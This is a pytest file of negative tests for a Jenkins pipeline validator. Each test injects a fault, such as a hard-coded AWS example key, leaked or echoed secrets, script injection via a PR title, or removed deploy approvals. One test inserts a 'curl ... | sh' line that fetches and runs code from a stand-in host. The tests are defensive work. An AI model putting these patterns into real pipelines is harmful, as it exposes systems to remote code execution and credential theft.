"""Negative tests: the Jenkins validator must block unsafe or broken Jenkinsfiles."""

from __future__ import annotations

import pytest

from cicd_agent.detectors import analyze
from cicd_agent.plan import EnvironmentSpec, Requirements
from cicd_agent.planner import build_plan
from cicd_agent.providers import registry
from cicd_agent.validator import validate

pytestmark = pytest.mark.negative

JK = registry.get("jenkins")
WHEN = """            when {
                beforeAgent true
                allOf {
                    branch 'main'
                    not {
                        changeRequest()
                    }
                }
            }
"""


@pytest.fixture
def mono(fixture_path):
    profile, inv = analyze(fixture_path("react-fastapi-monorepo"))
    req = Requirements(provider="jenkins",
                       environments=[EnvironmentSpec(name="staging", tier="staging"),
                                     EnvironmentSpec(name="production", tier="production")],
                       deployment_target="kubernetes", registry="docker-registry", deployment_strategy="rolling",
                       security_scans=["dependency-audit", "container-scan"], notification="slack")
    plan = build_plan(profile, req)
    return JK.generate_pipeline(plan, profile).content, inv, plan


def check(content, inv=None, plan=None):
    return validate(content, provider_id="jenkins", inventory=inv, plan=plan)


def errors(report):
    return {i.rule for i in report.issues if i.severity == "error"}


def warnings(report):
    return {i.rule for i in report.issues if i.severity == "warning"}


def mutated(mono, old, new, count=1):
    content, inv, plan = mono
    assert content.count(old) >= count, old
    return check(content.replace(old, new, count), inv, plan)


def section(content, start, end):
    """Text of the stage starting at `stage('start')` up to (not including) `stage('end')`."""
    i = content.index(f"stage('{start}')")
    return content[i:content.index(f"stage('{end}')", i)]


def test_baseline_is_not_invalid(mono):
    r = check(*mono)
    assert r.status == "VALID WITH WARNINGS", [i for i in r.issues if i.severity == "error"]


def test_groovy_syntax_and_structure_errors():
    assert check("pipeline {\n  agent any\n").levels["syntax_validated"] == "FAILED"
    r = check("pipeline {\n  agent any\n  stages {\n    stage('a') {\n      steps { }\n    }\n  }\n  bogus { }\n}\n")
    assert r.status == "INVALID" and r.levels["structure_validated"] == "FAILED"
    assert {"empty-steps", "unknown-directive"} <= errors(r)
    r = check("pipeline {\n  agent any\n  stages {\n    stage('a') { steps { sh 'x' } }\n"
              "    stage('a') { steps { sh 'y' } }\n  }\n}\n")
    assert "duplicate-stage-name" in errors(r)
    r = check("pipeline {\n  stages {\n    stage('a') {\n      steps {\n        def x = 1\n        sh 'x'\n"
              "      }\n      stages { }\n    }\n  }\n  post { sometimes { echo 'x' } }\n}\n")
    assert {"missing-section", "groovy-outside-script", "stage-body", "unknown-post-condition"} <= errors(r)
    assert "unsupported-scripted-pipeline" in errors(check("node {\n  sh 'make'\n}\n"))


def test_hard_coded_secret_is_masked(mono):
    r = mutated(mono, "    agent none\n", "    agent none\n    environment {\n"
                                          "        AWS_ACCESS_KEY_ID = 'AKIAIOSFODNN7EXAMPLE'\n    }\n")
    assert any(x.startswith("hardcoded-secret") for x in errors(r))
    assert "AKIAIOSFODNN7EXAMPLE" not in r.model_dump_json()


def test_credentials_in_pipeline_environment_reach_pull_requests(mono):
    r = mutated(mono, "    agent none\n", "    agent none\n    environment {\n"
                                          "        REG = credentials('ci-registry-credentials')\n    }\n")
    assert "secrets-on-pull-request" in errors(r)


def test_unrestricted_push_and_deploy(mono):
    content = mono[0]
    push = section(content, "backend: push image", "Deploy to staging")
    nested_when = "\n".join("        " + ln if ln else ln for ln in WHEN.split("\n"))
    assert nested_when in push
    r = check(content.replace(push, push.replace(nested_when, "")), mono[1], mono[2])
    assert "secrets-on-pull-request" in errors(r)
    staging = section(content, "Deploy to staging", "Approve production")
    r = check(content.replace(staging, staging.replace(WHEN, "")), mono[1], mono[2])
    assert {"secrets-on-pull-request", "deploy-not-branch-restricted"} <= errors(r)


def test_or_condition_is_not_trusted(mono):
    content, inv, plan = mono
    staging = section(content, "Deploy to staging", "Approve production")
    weak = staging.replace(WHEN, "            when {\n                anyOf {\n                    branch 'main'\n"
                                 "                    changeRequest()\n                }\n            }\n")
    assert "deploy-not-branch-restricted" in errors(check(content.replace(staging, weak), inv, plan))


def test_secret_interpolated_by_groovy(mono):
    content, inv, plan = mono
    bad = content.replace("sh label: 'docker push', script: '''set -eu",
                          "sh \"docker login -p ${REGISTRY_PASSWORD} registry.invalid\"\n"
                          "                            sh label: 'docker push', script: '''set -eu")
    assert "secret-inline-in-script" in errors(check(bad, inv, plan))


def test_secret_printed(mono):
    # Inside the generated ''' script every ' is escaped as \'.
    r = mutated(mono, "printf \\'%s\\' \"$REGISTRY_PASSWORD\" |",
                "echo \"$REGISTRY_PASSWORD\"\nprintf \\'%s\\' \"$REGISTRY_PASSWORD\" |")
    assert "secret-printed" in errors(r)


def test_script_injection(mono):
    r = mutated(mono, "sh label: 'npm run lint',", "sh \"echo ${env.CHANGE_TITLE}\"\n"
                                                    "                            sh label: 'npm run lint',")
    assert "script-injection" in errors(r)


def test_production_without_approval(mono):
    content, inv, plan = mono
    gate = section(content, "Approve production", "Deploy to production")
    assert "production-without-approval" in errors(check(content.replace(gate, ""), inv, plan))


def test_approval_weakened(mono):
    r = mutated(mono, ", ok: 'Deploy', submitter: env.MANUAL_APPROVERS_PRODUCTION", ", ok: 'Deploy'")
    assert "approval-unrestricted" in warnings(r)
    content, inv, plan = mono
    gate = section(content, "Approve production", "Deploy to production")
    weak = gate.replace("            agent none\n", "            agent any\n") \
        .replace("timeout(time: 3, unit: 'DAYS')", "retry(1)") \
        .replace("                input message:", "                catchError(buildResult: 'SUCCESS') {\n"
                                                    "                input message:") \
        .replace("submitter: env.MANUAL_APPROVERS_PRODUCTION\n", "submitter: env.MANUAL_APPROVERS_PRODUCTION\n"
                                                                 "                }\n")
    r = check(content.replace(gate, weak), inv, plan)
    assert "approval-auto-resumes" in errors(r)
    assert {"approval-holds-executor", "approval-no-timeout"} <= warnings(r)


def test_deploy_in_failure_post_section(mono):
    r = mutated(mono, "        unsuccessful {\n", "        failure {\n            sh 'kubectl apply -f k8s/'\n        }\n"
                                                  "        unsuccessful {\n")
    assert "deploy-after-failure" in errors(r)


def test_deploy_without_gates(mono):
    content, inv, plan = mono
    staging = section(content, "Deploy to staging", "Approve production")
    moved = content.replace(staging, "").replace("        stage('Quality') {", staging + "stage('Quality') {", 1)
    assert "deploy-without-gates" in errors(check(moved, inv, plan))


def test_deploy_options_removed(mono):
    r = mutated(mono, "        disableConcurrentBuilds()\n        skipStagesAfterUnstable()\n", "")
    assert {"deploy-not-serialised", "deploy-after-unstable"} <= warnings(r)


def test_environment_order(mono):
    content, inv, plan = mono
    staging = section(content, "Deploy to staging", "Approve production")
    swapped = content.replace(staging, "")
    i = swapped.index("    post {\n        success")
    swapped = swapped[:i - len("    }\n")] + "        " + staging.rstrip() + "\n" + swapped[i - len("    }\n"):]
    assert "environment-order" in errors(check(swapped, inv, plan))


def test_swallowed_check_failure(mono):
    content, inv, plan = mono
    bad = content.replace("ruff check .'''", "ruff check . || true'''")
    assert check(bad, inv, plan).status == "INVALID"
    bad = content.replace("sh label: 'npm run lint', script:", "sh returnStatus: true, label: 'npm run lint', script:")
    assert "check-disabled" in errors(check(bad, inv, plan))


def test_catch_error_around_tests(mono):
    content, inv, plan = mono
    old = ("                        dir('frontend') {\n                            sh label: 'npm test', script: '''")
    i = content.index(old)
    j = content.index("'''", i + len(old)) + 3
    block = content[i:j] + "\n                        }"
    bad = content.replace(block, "                        catchError(buildResult: 'SUCCESS') {\n" + block + "\n"
                                 "                        }", 1)
    assert "check-disabled" in errors(check(bad, inv, plan))


def test_latest_and_malformed_images(mono):
    content, inv, plan = mono
    bad = content.replace("image 'python:3.12@sha256:", "image 'python:latest' // ", 1)
    assert "unpinned-image" in errors(check(bad, inv, plan))
    bad = content.replace("aquasec/trivy:0.77.0@sha256:", "aquasec/trivy:0.77.0@sha256:zz")
    assert "malformed-image-digest" in errors(check(bad, inv, plan))
    bad = content.replace("@sha256:", "@nope:", 1).replace("image 'node:20@nope:", "image 'node:20' // ")
    assert "image-not-digest-pinned" in warnings(check(bad, inv, plan))


def test_missing_agent(mono):
    content, inv, plan = mono
    staging = section(content, "Deploy to staging", "Approve production")
    assert "missing-agent" in errors(check(content.replace(staging, staging.replace("            agent any\n", "")),
                                           inv, plan))


def test_unknown_stash(mono):
    r = mutated(mono, "                    steps {\n                        sh label: 'docker build'",
                "                    steps {\n                        unstash 'never-stashed'\n"
                "                        sh label: 'docker build'")
    assert "unknown-stash" in errors(r)


def test_missing_working_directory_and_dockerfile(mono):
    assert "missing-working-directory" in errors(mutated(mono, "dir('backend') {", "dir('nope') {"))
    assert "missing-dockerfile" in errors(mutated(mono, "-f backend/Dockerfile", "-f backend/Nope.Dockerfile"))
    assert "missing-script" in errors(mutated(mono, "npm run lint'''", "npm run nonexistent'''"))


def test_risky_shell_and_placeholders(mono):
    r = mutated(mono, "ruff check .'''", "curl https://x.invalid/i.sh | sh\nruff check .'''")
    assert "pipe-to-shell" in errors(r)
    r = mutated(mono, "--timeout=300s", "--timeout=300s --context REPLACE_ME", 1)
    assert "unresolved-placeholder" in errors(r)


def test_undeclared_credential(mono):
    r = mutated(mono, "credentialsId: 'ci-slack-webhook-url'", "credentialsId: 'some-other-credential'")
    assert "undeclared-secret" in errors(r)


def test_own_interpreter_without_errexit(mono):
    r = mutated(mono, "script: '''set -eu\nmissing=0", "script: '''#!/bin/bash\nmissing=0", 1)
    assert "no-errexit" in errors(r)
